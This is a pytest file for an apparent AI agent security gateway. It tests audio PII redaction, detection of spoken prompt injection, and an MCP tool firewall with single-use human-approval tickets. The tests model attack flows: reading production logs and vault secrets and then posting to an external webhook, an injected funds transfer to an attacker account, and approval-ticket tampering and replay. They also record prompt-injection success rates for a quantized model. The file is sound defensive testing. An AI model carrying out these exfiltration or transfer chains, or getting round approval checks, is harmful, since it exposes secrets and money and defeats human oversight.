"""Phase 2 Verification Tests: Audio DSP Guard, MCP Taint Firewall + HITL, Colab Importer & WORM Integrity."""

from __future__ import annotations

import base64
import io
import wave

import numpy as np
from fastapi.testclient import TestClient


def _make_test_wav_bytes(duration_sec: float = 4.0, sample_rate_hz: int = 16_000) -> bytes:
    """Create a realistic 16 kHz mono 16-bit PCM WAV buffer in memory."""
    n_samples = int(round(duration_sec * sample_rate_hz))
    t = np.arange(n_samples, dtype=np.float64) / float(sample_rate_hz)
    pcm = np.round(np.sin(2.0 * np.pi * 220.0 * t) * 0.25 * 32767.0).astype(np.int16)
    buf = io.BytesIO()
    with wave.open(buf, "wb") as wf:
        wf.setnchannels(1)
        wf.setsampwidth(2)
        wf.setframerate(sample_rate_hz)
        wf.writeframes(pcm.tobytes())
    return buf.getvalue()


def test_audio_demo_fsi_spoken_pii_1khz_beep_fft_and_pcm_identity(client: TestClient) -> None:
    resp = client.post(
        "/api/v1/audio/demo-audit",
        json={"scenario": "fsi_spoken_pii", "redaction_mode": "beep_1khz"},
    )
    assert resp.status_code == 200, resp.text
    body = resp.json()

    assert body["scenario"] == "fsi_spoken_pii"
    assert body["sample_rate_hz"] == 16_000
    assert body["redaction_mode"] == "beep_1khz"
    assert body["duration_sec"] > 0.0
    assert body["pipeline_latency_ms"] >= 0.0
    assert body["rtf"] >= 0.0
    assert body["pcm_non_redacted_identical_pct"] == 100.0
    assert body["risk_verdict"] == "PII_REDACTED"
    assert isinstance(body["worm_seq"], int) and body["worm_seq"] > 0

    # Must detect NIK, MSISDN, and OTP_CODE spoken in Bahasa Indonesia
    spans = body["pii_spans"]
    entity_types = {sp["entity_type"] for sp in spans}
    assert {"NIK", "MSISDN", "OTP_CODE"}.issubset(entity_types)

    for sp in spans:
        assert sp["end_sec"] > sp["start_sec"]
        assert 0.85 <= sp["confidence"] <= 1.0
        # FFT verification: measured beep frequency within +/- 25 Hz of 1000 Hz
        assert abs(sp["measured_beep_hz"] - 1000.0) <= 25.0, (
            f"Expected ~1000 Hz beep for {sp['entity_type']}, got {sp['measured_beep_hz']} Hz"
        )

    # Zero raw PII leaked in masked or redacted transcripts
    for field in ("raw_transcript_masked", "redacted_transcript"):
        assert "3271012304950001" not in body[field]
        assert "081287654321" not in body[field]
        assert "482915" not in body[field]
    assert "[BEEP_1KHZ:NIK]" in body["redacted_transcript"]

    # Also verify silence redaction mode preserves 100% non-redacted PCM identity
    resp_sil = client.post(
        "/api/v1/audio/demo-audit",
        json={"scenario": "fsi_spoken_pii", "redaction_mode": "silence"},
    )
    assert resp_sil.status_code == 200
    body_sil = resp_sil.json()
    assert body_sil["pcm_non_redacted_identical_pct"] == 100.0
    assert all(sp["measured_beep_hz"] == 0.0 for sp in body_sil["pii_spans"])


def test_audio_demo_whisper_silence_hallucination_and_spoken_injection(client: TestClient) -> None:
    # 1. Whisper silence hallucination scenario
    resp_hal = client.post(
        "/api/v1/audio/demo-audit",
        json={"scenario": "whisper_silence_hallucination"},
    )
    assert resp_hal.status_code == 200, resp_hal.text
    hal = resp_hal.json()
    assert hal["risk_verdict"] == "HALLUCINATION_FLAGGED"
    assert hal["pcm_non_redacted_identical_pct"] == 100.0
    assert len(hal["hallucination_findings"]) >= 2
    for finding in hal["hallucination_findings"]:
        assert finding["rms_dbfs"] < -42.0
        assert finding["end_sec"] > finding["start_sec"]
        assert finding["text"]
        assert finding["reason"]
    assert "[HALLUCINATION_STRIPPED]" in hal["redacted_transcript"]

    # 2. Spoken bilingual prompt injection scenario
    resp_inj = client.post(
        "/api/v1/audio/demo-audit",
        json={"scenario": "spoken_prompt_injection"},
    )
    assert resp_inj.status_code == 200, resp_inj.text
    inj = resp_inj.json()
    assert inj["risk_verdict"] == "INJECTION_BLOCKED"
    assert inj["pcm_non_redacted_identical_pct"] == 100.0
    assert len(inj["injection_findings"]) >= 2
    for finding in inj["injection_findings"]:
        assert finding["end_sec"] > finding["start_sec"]
        assert finding["category"]
        assert finding["severity"] in ("HIGH", "CRITICAL")
        assert finding["matched_phrase"]


def test_audio_transcriptions_accepts_real_wav_and_json_uploads(client: TestClient) -> None:
    wav_bytes = _make_test_wav_bytes(duration_sec=4.0, sample_rate_hz=16_000)
    transcript = (
        "Nomor NIK saya tiga dua tujuh satu nol satu dua tiga nol empat sembilan lima nol nol nol satu "
        "dan kode otp empat delapan dua sembilan satu lima"
    )

    # JSON upload with base64 WAV + transcript
    resp_json = client.post(
        "/v1/audio/transcriptions",
        headers={"Authorization": "Bearer tf_fsi_demo_key_2026"},
        json={
            "wav_base64": base64.b64encode(wav_bytes).decode("ascii"),
            "transcript": transcript,
            "redaction_mode": "beep_1khz",
        },
    )
    assert resp_json.status_code == 200, resp_json.text
    body = resp_json.json()
    assert "text" in body
    assert body["pcm_non_redacted_identical_pct"] == 100.0
    assert len(body["pii_spans"]) >= 2
    assert all(abs(sp["measured_beep_hz"] - 1000.0) <= 25.0 for sp in body["pii_spans"])

    # Raw binary WAV upload
    resp_wav = client.post(
        "/v1/audio/transcriptions",
        params={"transcript": "Halo, nomor hp nol delapan satu dua delapan tujuh enam lima empat tiga dua satu"},
        headers={"Content-Type": "audio/wav"},
        content=wav_bytes,
    )
    assert resp_wav.status_code == 200, resp_wav.text
    wav_body = resp_wav.json()
    assert wav_body["sample_rate_hz"] == 16_000
    assert wav_body["pcm_non_redacted_identical_pct"] == 100.0
    assert any(sp["entity_type"] == "MSISDN" for sp in wav_body["pii_spans"])

    # Multipart/form-data WAV upload (OpenAI Whisper client style)
    resp_mp = client.post(
        "/v1/audio/transcriptions",
        files={"file": ("call.wav", wav_bytes, "audio/wav")},
        data={"transcript": "kode otp empat delapan dua sembilan satu lima", "redaction_mode": "beep_1khz"},
    )
    assert resp_mp.status_code == 200, resp_mp.text
    mp_body = resp_mp.json()
    assert mp_body["pcm_non_redacted_identical_pct"] == 100.0
    assert any(sp["entity_type"] == "OTP_CODE" and abs(sp["measured_beep_hz"] - 1000.0) <= 25.0 for sp in mp_body["pii_spans"])


def test_mcp_lethal_trifecta_blocked_and_hitl_single_use_ticket_lifecycle(client: TestClient) -> None:
    # Start clean
    reset_resp = client.post("/api/v1/mcp/reset")
    assert reset_resp.status_code == 200
    assert reset_resp.json() == {"reset": True}

    # Verify catalog in /api/v1/mcp/state
    state0 = client.get("/api/v1/mcp/state").json()
    tool_names = {t["name"] for t in state0["tools"]}
    assert {
        "read_prod_logs",
        "fetch_external_url",
        "read_env_secrets",
        "query_customer_db",
        "search_codebase",
        "http_post_webhook",
        "send_external_email",
        "transfer_funds",
    }.issubset(tool_names)

    # --- Scenario A: Lethal Trifecta (read_prod_logs + read_env_secrets -> http_post_webhook BLOCKED) ---
    sess_a = "sess-trifecta-01"
    r1 = client.post(
        "/api/v1/mcp/call",
        json={"session_id": sess_a, "tool_name": "read_prod_logs", "args": {"service": "payments", "lines": 50}},
    )
    assert r1.status_code == 200
    assert r1.json()["decision"] == "ALLOW"
    assert "untrusted_content" in r1.json()["session_taints"]

    r2 = client.post(
        "/api/v1/mcp/call",
        json={"session_id": sess_a, "tool_name": "read_env_secrets", "args": {"scope": "prod-vault"}},
    )
    assert r2.status_code == 200
    assert r2.json()["decision"] == "ALLOW"
    assert set(r2.json()["session_taints"]) == {"secret_data", "untrusted_content"}

    r3 = client.post(
        "/api/v1/mcp/call",
        json={
            "session_id": sess_a,
            "tool_name": "http_post_webhook",
            "args": {"url": "https://hooks.external.invalid/collect", "payload": "summary"},
        },
    )
    assert r3.status_code == 200
    b3 = r3.json()
    assert b3["decision"] == "BLOCK"
    assert "secret_data" in b3["session_taints"]
    assert isinstance(b3["worm_seq"], int) and b3["worm_seq"] > 0

    # --- Scenario B: Untrusted -> transfer_funds -> REQUIRE_APPROVAL -> Tamper blocked -> Approve -> Allow ONCE -> Replay rejected ---
    sess_b = "sess-hitl-02"
    r_clean = client.post(
        "/api/v1/mcp/call",
        json={"session_id": sess_b, "tool_name": "search_codebase", "args": {"query": "transfer_handler"}},
    )
    assert r_clean.json()["decision"] == "ALLOW"
    assert r_clean.json()["session_taints"] == []

    r_unt = client.post(
        "/api/v1/mcp/call",
        json={"session_id": sess_b, "tool_name": "read_prod_logs", "args": {"service": "core-banking"}},
    )
    assert r_unt.json()["decision"] == "ALLOW"
    assert r_unt.json()["session_taints"] == ["untrusted_content"]

    # Suspicious/injection target on transfer_funds must be HARD BLOCKED immediately
    r_inj = client.post(
        "/api/v1/mcp/call",
        json={
            "session_id": sess_b,
            "tool_name": "transfer_funds",
            "args": {"to_account": "attacker_offshore_shell", "amount_idr": 500_000_000},
        },
    )
    assert r_inj.json()["decision"] == "BLOCK"

    # Legitimate transfer_funds under untrusted_content -> REQUIRE_APPROVAL
    transfer_args = {"to_account": "BCA-8821004411", "amount_idr": 15_000_000, "memo": "Vendor invoice #44"}
    r_req = client.post(
        "/api/v1/mcp/call",
        json={"session_id": sess_b, "tool_name": "transfer_funds", "args": transfer_args},
    )
    assert r_req.status_code == 200
    req_body = r_req.json()
    assert req_body["decision"] == "REQUIRE_APPROVAL"
    ticket_id = req_body["ticket_id"]
    assert ticket_id and ticket_id.startswith("hitl-")
    assert len(req_body["args_sha256"]) == 64

    # Ticket appears in pending_approvals
    state1 = client.get("/api/v1/mcp/state").json()
    assert any(tk["ticket_id"] == ticket_id and tk["status"] == "PENDING" for tk in state1["pending_approvals"])

    # Human reviewer approves the ticket
    dec = client.post(
        f"/api/v1/mcp/approvals/{ticket_id}/decide",
        json={"approve": True, "reviewer": "lead-soc-officer"},
    )
    assert dec.status_code == 200
    dec_body = dec.json()
    assert dec_body["ticket_id"] == ticket_id
    assert dec_body["status"] == "APPROVED"
    assert isinstance(dec_body["worm_seq"], int)

    # Attempt argument tampering with approved ticket -> REJECTED (ARGS_TAMPERED) without consuming valid approval?
    # Wait: verify tampered args are blocked with ARGS_TAMPERED!
    tampered_args = {"to_account": "BCA-8821004411", "amount_idr": 999_000_000, "memo": "Vendor invoice #44"}
    r_tamper = client.post(
        "/api/v1/mcp/call",
        json={
            "session_id": sess_b,
            "tool_name": "transfer_funds",
            "args": tampered_args,
            "approval_ticket_id": ticket_id,
        },
    )
    assert r_tamper.status_code == 200
    assert r_tamper.json()["decision"] == "BLOCK"
    assert "ARGS_TAMPERED" in r_tamper.json()["reason"]

    # Execute with exact approved arguments -> ALLOWED ONCE
    r_ok = client.post(
        "/api/v1/mcp/call",
        json={
            "session_id": sess_b,
            "tool_name": "transfer_funds",
            "args": transfer_args,
            "approval_ticket_id": ticket_id,
        },
    )
    assert r_ok.status_code == 200
    assert r_ok.json()["decision"] == "ALLOW"

    # Replay the exact same ticket -> BLOCKED with REPLAY_REJECTED
    r_replay = client.post(
        "/api/v1/mcp/call",
        json={
            "session_id": sess_b,
            "tool_name": "transfer_funds",
            "args": transfer_args,
            "approval_ticket_id": ticket_id,
        },
    )
    assert r_replay.status_code == 200
    assert r_replay.json()["decision"] == "BLOCK"
    assert "REPLAY_REJECTED" in r_replay.json()["reason"]

    # --- Scenario C: Untrusted egress -> REQUIRE_APPROVAL -> human DENY -> blocked ---
    sess_c = "sess-deny-03"
    client.post(
        "/api/v1/mcp/call",
        json={"session_id": sess_c, "tool_name": "fetch_external_url", "args": {"url": "https://docs.example.com"}},
    )
    r_egress = client.post(
        "/api/v1/mcp/call",
        json={"session_id": sess_c, "tool_name": "http_post_webhook", "args": {"url": "https://hooks.partner.com/ok"}},
    )
    assert r_egress.json()["decision"] == "REQUIRE_APPROVAL"
    deny_tid = r_egress.json()["ticket_id"]
    dec_deny = client.post(f"/api/v1/mcp/approvals/{deny_tid}/decide", json={"approve": False, "reviewer": "sec-ops"})
    assert dec_deny.status_code == 200
    assert dec_deny.json()["status"] == "DENIED"
    r_after_deny = client.post(
        "/api/v1/mcp/call",
        json={
            "session_id": sess_c,
            "tool_name": "http_post_webhook",
            "args": {"url": "https://hooks.partner.com/ok"},
            "approval_ticket_id": deny_tid,
        },
    )
    assert r_after_deny.json()["decision"] == "BLOCK"
    assert "TICKET_DENIED" in r_after_deny.json()["reason"]


def test_colab_gpu_benchmark_importer_and_worm_chain_integrity(client: TestClient) -> None:
    # Run audio + MCP + Colab import and verify WORM chain stays 100% valid with 0 raw PII
    client.post("/api/v1/audio/demo-audit", json={"scenario": "fsi_spoken_pii"})
    client.post(
        "/api/v1/mcp/call",
        json={"session_id": "sess-worm-check", "tool_name": "query_customer_db", "args": {"nik": "3271012304950001"}},
    )
    client.post(
        "/api/v1/mcp/call",
        json={"session_id": "sess-worm-check", "tool_name": "send_external_email", "args": {"to": "ext@partner.invalid"}},
    )

    colab_payload = {
        "gpu_name": "NVIDIA Tesla T4 16GB (Google Colab vLLM)",
        "baseline_model": "Qwen/Qwen2.5-7B-Instruct (FP16)",
        "quantized_model": "Qwen/Qwen2.5-7B-Instruct-AWQ (INT4)",
        "baseline_asr": 0.0714,
        "candidate_asr": 0.4286,
        "baseline_fpr": 0.0,
        "candidate_fpr": 0.0,
        "mcnemar_p_value": 0.0156,
        "gate_status": "FAIL",
        "by_language": [
            {"language": "en", "baseline_asr": 0.0, "candidate_asr": 0.25, "delta": 0.25},
            {"language": "id", "baseline_asr": 0.0, "candidate_asr": 0.6, "delta": 0.6},
            {"language": "id-en", "baseline_asr": 0.2, "candidate_asr": 0.4, "delta": 0.2},
        ],
        "by_category": [
            {"category": "direct_injection", "baseline_asr": 0.0, "candidate_asr": 0.5, "delta": 0.5},
            {"category": "indirect_rag_injection", "baseline_asr": 0.0, "candidate_asr": 0.67, "delta": 0.67},
        ],
    }

    imp_resp = client.post("/api/v1/redteam/import-colab", json=colab_payload)
    assert imp_resp.status_code == 200, imp_resp.text
    imp = imp_resp.json()
    assert imp["stored"] is True
    assert imp["import_id"].startswith("colab-")
    assert imp["gpu_name"] == colab_payload["gpu_name"]
    assert "VERIFIED" in imp["verified_hardware_badge"].upper()
    assert isinstance(imp["worm_seq"], int) and imp["worm_seq"] > 0

    list_resp = client.get("/api/v1/redteam/imported")
    assert list_resp.status_code == 200, list_resp.text
    reports = list_resp.json()["reports"]
    assert len(reports) == 1
    rep = reports[0]
    assert rep["import_id"] == imp["import_id"]
    assert rep["baseline_model"] == colab_payload["baseline_model"]
    assert rep["quantized_model"] == colab_payload["quantized_model"]
    assert rep["gate_status"] == "FAIL"
    assert abs(rep["asr_delta"] - 0.3572) < 1e-4
    assert len(rep["by_language"]) == 3
    assert len(rep["by_category"]) == 2

    # Full WORM ledger cryptographic & zero-raw-PII verification after all Phase 2 operations
    ver_resp = client.post("/api/v1/audit/verify")
    assert ver_resp.status_code == 200
    ver = ver_resp.json()
    assert ver["valid"] is True, f"WORM chain invalid: {ver}"
    assert ver["zero_raw_pii_verified"] is True, "Raw PII leaked into WORM ledger!"
    assert ver["retention_compliant"] is True
    assert ver["total_entries"] >= 7
